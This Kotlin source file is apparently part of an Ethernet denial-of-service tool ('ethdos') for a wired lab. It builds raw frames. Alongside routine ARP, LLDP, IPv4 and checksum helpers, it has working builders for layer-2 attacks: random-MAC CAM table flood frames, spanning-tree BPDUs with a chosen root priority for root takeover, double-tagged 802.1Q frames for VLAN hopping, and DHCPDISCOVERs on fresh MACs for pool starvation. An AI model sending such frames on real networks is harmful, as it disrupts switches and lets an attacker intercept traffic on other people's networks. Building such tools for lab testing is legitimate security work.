package com.erikraft.tool.network.ethdos

import java.io.ByteArrayOutputStream
import java.util.Locale
import java.util.Random

/**
 * Ethernet II / IEEE 802.3 frame construction for the wired lab.
 *
 * Everything here is pure: builders take the bytes they need and return a complete frame,
 * padded to the 60-byte minimum payload the wire expects (the 4-byte FCS is added by the
 * NIC). No builder touches a socket, so the encoders are unit-testable off-device.
 */
object EthernetFrames {
    const val ETHERTYPE_IPV4 = 0x0800
    const val ETHERTYPE_ARP = 0x0806
    const val ETHERTYPE_8021Q = 0x8100
    const val ETHERTYPE_LLDP = 0x88CC

    const val BROADCAST_MAC = "ff:ff:ff:ff:ff:ff"
    const val STP_MULTICAST_MAC = "01:80:c2:00:00:00"
    const val LLDP_MULTICAST_MAC = "01:80:c2:00:00:0e"
    const val MIN_FRAME_BYTES = 60

    private const val DHCP_MAGIC_COOKIE = 0x63825363

    /** Parses `aa:bb:cc:dd:ee:ff`, `aa-bb-...` or 12 hex digits. Rejects anything else. */
    fun mac(text: String): ByteArray {
        val hex = text.trim().replace(":", "").replace("-", "").replace(".", "")
        require(hex.length == 12 && hex.all { it.isHexDigit() }) { "Invalid MAC address: $text" }
        return ByteArray(6) { index ->
            hex.substring(index * 2, index * 2 + 2).toInt(16).toByte()
        }
    }

    /** Parses dotted-quad IPv4 into its unsigned 32-bit value. */
    fun ipv4(text: String): Int {
        val parts = text.trim().split('.')
        require(parts.size == 4) { "Invalid IPv4 address: $text" }
        var value = 0
        for (part in parts) {
            val octet = part.toIntOrNull() ?: throw IllegalArgumentException("Invalid IPv4 address: $text")
            require(octet in 0..255) { "Invalid IPv4 address: $text" }
            value = (value shl 8) or octet
        }
        return value
    }

    fun ipv4ToString(value: Int): String =
        "${(value ushr 24) and 0xFF}.${(value ushr 16) and 0xFF}.${(value ushr 8) and 0xFF}.${value and 0xFF}"

    fun networkMask(prefixLength: Int): Int {
        require(prefixLength in 0..32) { "Invalid prefix length: $prefixLength" }
        return if (prefixLength == 0) 0 else (-1 shl (32 - prefixLength))
    }

    /** Random MAC with the locally-administered bit set, so it can never collide with a NIC vendor OUI. */
    fun randomLocallyAdministeredMac(random: Random): ByteArray =
        ByteArray(6) { index ->
            val byte = random.nextInt(256)
            when (index) {
                0 -> ((byte and 0xFC) or 0x02).toByte()
                else -> byte.toByte()
            }
        }

    fun randomIpv4InSubnet(random: Random, network: Int, prefixLength: Int): Int {
        val hostBits = 32 - prefixLength
        if (hostBits <= 0) return network
        val hostMask = (1L shl hostBits) - 1
        val host = (random.nextLong() and hostMask)
        return ((network.toLong() and 0xFFFFFFFFL) and hostMask.inv()).toInt() or host.toInt()
    }

    fun arpRequest(
        senderMac: ByteArray,
        senderIp: Int,
        targetIp: Int,
        targetMac: ByteArray = mac(BROADCAST_MAC),
    ): ByteArray = arp(operation = 1, senderMac, senderIp, targetMac, targetIp)

    fun arpReply(
        senderMac: ByteArray,
        senderIp: Int,
        targetMac: ByteArray,
        targetIp: Int,
    ): ByteArray = arp(operation = 2, senderMac, senderIp, targetMac, targetIp)

    private fun arp(
        operation: Int,
        senderMac: ByteArray,
        senderIp: Int,
        targetMac: ByteArray,
        targetIp: Int,
    ): ByteArray {
        require(senderMac.size == 6 && targetMac.size == 6) { "MAC addresses must be six bytes" }
        val frame = ByteArray(14 + 28)
        System.arraycopy(targetMac, 0, frame, 0, 6)
        System.arraycopy(senderMac, 0, frame, 6, 6)
        putU16(frame, 12, ETHERTYPE_ARP)
        putU16(frame, 14, 1)
        putU16(frame, 16, ETHERTYPE_IPV4)
        frame[18] = 6
        frame[19] = 4
        putU16(frame, 20, operation)
        System.arraycopy(senderMac, 0, frame, 22, 6)
        putU32(frame, 28, senderIp)
        System.arraycopy(targetMac, 0, frame, 32, 6)
        putU32(frame, 38, targetIp)
        return pad(frame)
    }

    /**
     * A DHCPDISCOVER built on a fresh client MAC. `xid` and `hostname` are caller-supplied so the
     * pacing loop can vary them and tests can assert exact bytes.
     */
    fun dhcpDiscover(clientMac: ByteArray, xid: Int, hostname: String): ByteArray {
        require(clientMac.size == 6) { "Client MAC must be six bytes" }
        require(hostname.length <= 32) { "Hostname must be 32 characters or fewer" }
        require(hostname.none { it.isISOControl() }) { "Hostname must not contain control characters" }

        val options = ByteArrayOutputStream().apply {
            write(53); write(1); write(1)                       // DHCP message type: DISCOVER
            write(61); write(7); write(1); write(clientMac)     // client identifier
            write(55); write(4); write(1); write(3); write(6); write(15) // subnet, router, DNS, domain
            val host = hostname.toByteArray(Charsets.US_ASCII)
            write(12); write(host.size); write(host)            // host name
            val vendor = "erikraft-ethdos".toByteArray(Charsets.US_ASCII)
            write(60); write(vendor.size); write(vendor)        // vendor class
            write(255)                                          // end
        }.toByteArray()

        val bootp = ByteArray(236 + 4 + options.size)
        bootp[0] = 1                                            // op: BOOTREQUEST
        bootp[1] = 1                                            // htype: Ethernet
        bootp[2] = 6                                            // hlen
        putU32(bootp, 4, xid)
        putU16(bootp, 8, 0)                                     // secs
        putU16(bootp, 10, 0x8000)                               // flags: broadcast
        System.arraycopy(clientMac, 0, bootp, 28, 6)            // chaddr
        putU32(bootp, 236, DHCP_MAGIC_COOKIE)
        System.arraycopy(options, 0, bootp, 240, options.size)

        val udp = ByteArray(8 + bootp.size)
        putU16(udp, 0, 68)
        putU16(udp, 2, 67)
        putU16(udp, 4, udp.size)
        putU16(udp, 6, 0)                                       // UDP checksum optional for IPv4
        System.arraycopy(bootp, 0, udp, 8, bootp.size)

        val ip = ipv4Packet(
            sourceIp = 0,
            destinationIp = 0xFFFFFFFF.toInt(),
            protocol = 17,
            ttl = 64,
            payload = udp,
        )

        val frame = ByteArray(14 + ip.size)
        System.arraycopy(mac(BROADCAST_MAC), 0, frame, 0, 6)
        System.arraycopy(clientMac, 0, frame, 6, 6)
        putU16(frame, 12, ETHERTYPE_IPV4)
        System.arraycopy(ip, 0, frame, 14, ip.size)
        return pad(frame)
    }

    /** Minimal valid IPv4 header + payload with a correct header checksum. */
    fun ipv4Packet(
        sourceIp: Int,
        destinationIp: Int,
        protocol: Int,
        ttl: Int,
        payload: ByteArray,
    ): ByteArray {
        val header = ByteArray(20)
        header[0] = 0x45
        header[1] = 0
        putU16(header, 2, 20 + payload.size)
        putU16(header, 4, 0)
        putU16(header, 6, 0x4000)                               // don't fragment
        header[8] = ttl.toByte()
        header[9] = protocol.toByte()
        putU32(header, 12, sourceIp)
        putU32(header, 16, destinationIp)
        putU16(header, 10, internetChecksum(header, 0, 20))
        val packet = ByteArray(20 + payload.size)
        System.arraycopy(header, 0, packet, 0, 20)
        System.arraycopy(payload, 0, packet, 20, payload.size)
        return packet
    }

    fun udpSegment(sourcePort: Int, destinationPort: Int, payload: ByteArray): ByteArray {
        val segment = ByteArray(8 + payload.size)
        putU16(segment, 0, sourcePort)
        putU16(segment, 2, destinationPort)
        putU16(segment, 4, segment.size)
        putU16(segment, 6, 0)
        System.arraycopy(payload, 0, segment, 8, payload.size)
        return segment
    }

    fun ethernetFrame(destinationMac: ByteArray, sourceMac: ByteArray, etherType: Int, payload: ByteArray): ByteArray {
        require(destinationMac.size == 6 && sourceMac.size == 6) { "MAC addresses must be six bytes" }
        val frame = ByteArray(14 + payload.size)
        System.arraycopy(destinationMac, 0, frame, 0, 6)
        System.arraycopy(sourceMac, 0, frame, 6, 6)
        putU16(frame, 12, etherType)
        System.arraycopy(payload, 0, frame, 14, payload.size)
        return pad(frame)
    }

    /** Random source + destination MAC and incompressible payload, sized to the link MTU. */
    fun camFloodFrame(random: Random, payloadBytes: Int): ByteArray {
        require(payloadBytes in 46..9000) { "Payload must be between 46 and 9000 bytes" }
        val payload = ByteArray(payloadBytes).also(random::nextBytes)
        payload[0] = 0x45
        payload[1] = 0
        return ethernetFrame(
            destinationMac = if (random.nextBoolean()) mac(BROADCAST_MAC) else randomLocallyAdministeredMac(random),
            sourceMac = randomLocallyAdministeredMac(random),
            etherType = ETHERTYPE_IPV4,
            payload = payload,
        )
    }

    /** IEEE 802.1D configuration BPDU with a caller-chosen root priority. */
    fun stpConfigurationBpdu(random: Random, rootPriority: Int): ByteArray {
        require(rootPriority in 0..65535) { "Bridge priority out of range" }
        val bpdu = ByteArray(35)
        putU16(bpdu, 0, 0)                                      // protocol id
        bpdu[2] = 0                                             // version
        bpdu[3] = 0                                             // type: configuration
        bpdu[4] = 0                                             // flags
        putU16(bpdu, 5, rootPriority)
        System.arraycopy(randomLocallyAdministeredMac(random), 0, bpdu, 7, 6)
        putU32(bpdu, 13, 0)                                     // root path cost
        putU16(bpdu, 17, rootPriority)
        System.arraycopy(randomLocallyAdministeredMac(random), 0, bpdu, 19, 6)
        putU16(bpdu, 25, 0x8001)                                // port id
        putU16(bpdu, 27, 0)                                     // message age
        putU16(bpdu, 29, 20)                                    // max age
        putU16(bpdu, 31, 2)                                     // hello time
        putU16(bpdu, 33, 15)                                    // forward delay
        val llc = byteArrayOf(0x42, 0x42, 0x03)
        val payload = llc + bpdu
        // 802.3 LLC frames carry a length in the type field, not an EtherType.
        return ethernetFrame(mac(STP_MULTICAST_MAC), randomLocallyAdministeredMac(random), payload.size, payload)
    }

    /** LLDP frame with chassis ID, port ID, TTL, system name and end TLV. */
    fun lldpFrame(chassisMac: ByteArray, systemName: String): ByteArray {
        val tlvs = ByteArrayOutputStream().apply {
            write(tlv(1, byteArrayOf(4) + chassisMac))          // chassis ID: MAC
            write(tlv(2, byteArrayOf(5) + "eth0".toByteArray(Charsets.US_ASCII))) // port ID: interface name
            write(tlv(3, byteArrayOf(0x00, 0x78)))              // TTL 120 s
            write(tlv(5, systemName.toByteArray(Charsets.UTF_8))) // system name
            write(0); write(0)                                  // end of LLDPDU
        }.toByteArray()
        return ethernetFrame(mac(LLDP_MULTICAST_MAC), chassisMac, ETHERTYPE_LLDP, tlvs)
    }

    /** 802.1Q double-tagged frame: the classic VLAN-hopping shape from an access port. */
    fun doubleTaggedFrame(
        destinationMac: ByteArray,
        sourceMac: ByteArray,
        outerVlan: Int,
        innerVlan: Int,
        payload: ByteArray,
    ): ByteArray {
        require(outerVlan in 1..4094 && innerVlan in 1..4094) { "VLAN IDs must be 1..4094" }
        // The outer TPID is the frame's EtherType; the tag body carries the outer TCI,
        // the inner TPID and the inner TCI.
        val tag = ByteArray(6)
        putU16(tag, 0, outerVlan and 0x0FFF)
        putU16(tag, 2, ETHERTYPE_8021Q)
        putU16(tag, 4, innerVlan and 0x0FFF)
        return ethernetFrame(destinationMac, sourceMac, ETHERTYPE_8021Q, tag + payload)
    }

    fun internetChecksum(data: ByteArray, offset: Int, length: Int): Int {
        require(offset >= 0 && length >= 0 && offset + length <= data.size) { "Checksum range out of bounds" }
        var sum = 0L
        var index = offset
        while (index + 1 < offset + length) {
            sum += ((data[index].toInt() and 0xFF) shl 8) or (data[index + 1].toInt() and 0xFF)
            index += 2
        }
        if (index < offset + length) sum += (data[index].toInt() and 0xFF) shl 8
        while (sum ushr 16 != 0L) sum = (sum and 0xFFFF) + (sum ushr 16)
        return sum.toInt().inv() and 0xFFFF
    }

    fun pad(frame: ByteArray): ByteArray {
        if (frame.size >= MIN_FRAME_BYTES) return frame
        return frame.copyOf(MIN_FRAME_BYTES)
    }

    private fun tlv(type: Int, value: ByteArray): ByteArray {
        require(value.size <= 511) { "TLV too long" }
        val header = (type shl 9) or value.size
        return byteArrayOf(
            ((header ushr 8) and 0xFF).toByte(),
            (header and 0xFF).toByte(),
        ) + value
    }

    private fun putU16(target: ByteArray, offset: Int, value: Int) {
        target[offset] = ((value ushr 8) and 0xFF).toByte()
        target[offset + 1] = (value and 0xFF).toByte()
    }

    private fun putU32(target: ByteArray, offset: Int, value: Int) {
        target[offset] = ((value ushr 24) and 0xFF).toByte()
        target[offset + 1] = ((value ushr 16) and 0xFF).toByte()
        target[offset + 2] = ((value ushr 8) and 0xFF).toByte()
        target[offset + 3] = (value and 0xFF).toByte()
    }

    private fun Char.isHexDigit(): Boolean = this in '0'..'9' || this in 'a'..'f' || this in 'A'..'F'

    fun describe(mac: ByteArray): String = mac.joinToString(":") { String.format(Locale.US, "%02x", it.toInt() and 0xFF) }
}
